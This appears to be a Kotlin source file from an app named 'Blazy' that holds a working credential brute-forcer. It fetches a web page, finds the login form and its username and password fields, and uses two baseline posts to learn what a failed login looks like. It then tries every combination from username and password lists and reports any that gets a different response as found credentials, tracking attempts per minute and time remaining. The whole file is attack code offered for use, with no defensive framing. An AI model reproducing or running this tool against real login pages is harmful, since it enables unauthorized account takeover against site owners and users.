package com.blazy.app.core

import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import kotlin.math.min

data class FoundCredentials(
    val url: String,
    val username: String,
    val password: String,
    val payload: Map<String, String>
)

data class FieldLocation(val username: String, val password: String)

class BruteForcer(
    private val usernames: List<String>,
    private val passwords: List<String>,
    private val onLog: (String) -> Unit,
    private val onFound: (FoundCredentials) -> Unit,
    private var cancelled: Boolean = false
) {
    fun cancel() { cancelled = true }

    private var attemptsCount = 0
    private var startMs = 0L

    suspend fun processUrl(url: String) = withContext(Dispatchers.IO) {
        startMs = System.currentTimeMillis()
        attemptsCount = 0
        EcosystemHub.emit(EcosystemEvent.AttackStarted("Blazy", url))
        onLog("Fetching $url ...")
        val response = Requester.get(url) ?: run {
            onLog("⚠ Could not reach $url")
            EcosystemHub.emit(EcosystemEvent.AttackStopped("Blazy", url, false))
            return@withContext
        }
        val form = FormParser.getLoginForm(response.body, url) ?: run { onLog("⚠ No login form found at $url"); return@withContext }

        onLog("✔ Login form detected → action: ${form.action}")
        val location = identifyFields(form.inputs) ?: run { onLog("⚠ Could not identify username/password fields"); return@withContext }
        onLog("  username field: ${location.username}  |  password field: ${location.password}")

        // Baseline requests
        val payload1 = genPayload("gsdug", "zf89h.eVui", location, form.inputs)
        val r1 = Requester.post(form.action, payload1) ?: run { onLog("⚠ Baseline request 1 failed"); return@withContext }
        val payload2 = genPayload("djgug", "zf59h.eBux", location, form.inputs)
        val r2 = Requester.post(form.action, payload2) ?: run { onLog("⚠ Baseline request 2 failed"); return@withContext }
        val factors = AnomalyDetector.define(r1, r2)
        onLog("✔ Anomaly baseline defined (${describeFactors(factors)})")
        onLog("Starting brute-force: ${usernames.size} usernames × ${passwords.size} passwords …")

        var tried = 0
        for (user in usernames) {
            if (cancelled) { onLog("⛔ Cancelled."); return@withContext }
            for (pass in passwords) {
                if (cancelled) { onLog("⛔ Cancelled."); return@withContext }
                tried++
                val payload = genPayload(user, pass, location, form.inputs)
                val resp = Requester.post(form.action, payload)
                if (resp != null && AnomalyDetector.compare(resp, factors).isNotEmpty()) {
                    onLog("🎯 FOUND! user=$user  pass=$pass  (tried $tried combos)")
                    onFound(FoundCredentials(url, user, pass, payload))
                    return@withContext
                }
                if (tried % 50 == 0) {
                    onLog("  … $tried combinations tried")
                    val elapsed = (System.currentTimeMillis() - startMs) / 1000.0
                    val perMin  = if (elapsed > 0) tried / elapsed * 60 else 0.0
                    val remaining = (usernames.size * passwords.size) - tried
                    val eta = if (perMin > 0) remaining / perMin else 0.0
                    EcosystemHub.updateStats("Blazy", EngineStats(
                        attempts = tried, failed = tried,
                        attemptsPerMin = perMin, etaMinutes = eta,
                        remaining = remaining, elapsedSec = elapsed
                    ))
                }
            }
        }
        onLog("✗ Exhausted ${tried} combinations. No credentials found.")
        EcosystemHub.emit(EcosystemEvent.AttackStopped("Blazy", url, false))
    }

    private fun genPayload(
        username: String, password: String,
        location: FieldLocation, inputs: List<FormInput>
    ): Map<String, String> {
        val payload = mutableMapOf<String, String>()
        for (input in inputs) {
            payload[input.name] = when (input.name) {
                location.password -> password
                location.username -> username
                else -> input.value
            }
        }
        payload["form"] = "submit"
        return payload
    }

    private fun identifyFields(inputs: List<FormInput>): FieldLocation? {
        val passwordField = inputs.firstOrNull { it.type == "password" }?.name ?: return null
        val usernameField = inputs.firstOrNull {
            it.type in listOf("text", "email", "tel") &&
            it.name != passwordField &&
            Regex("user|email|login|id|name|account", RegexOption.IGNORE_CASE).containsMatchIn(it.name)
        }?.name ?: inputs.firstOrNull { it.type in listOf("text", "email") && it.name != passwordField }?.name
            ?: return null
        return FieldLocation(usernameField, passwordField)
    }

    private fun describeFactors(f: Factors): String {
        val parts = mutableListOf<String>()
        if (f.sameCode != 0) parts.add("code=${f.sameCode}")
        if (f.sameBody != null) parts.add("sameBody")
        if (f.samePlaintext != null) parts.add("samePlaintext")
        if (f.linesNum >= 0) parts.add("lines=${f.linesNum}")
        if (f.linesDiff != null) parts.add("lineDiff")
        if (f.sameRedirect != null) parts.add("redirect=${f.sameRedirect}")
        return parts.joinToString(", ").ifEmpty { "none" }
    }
}
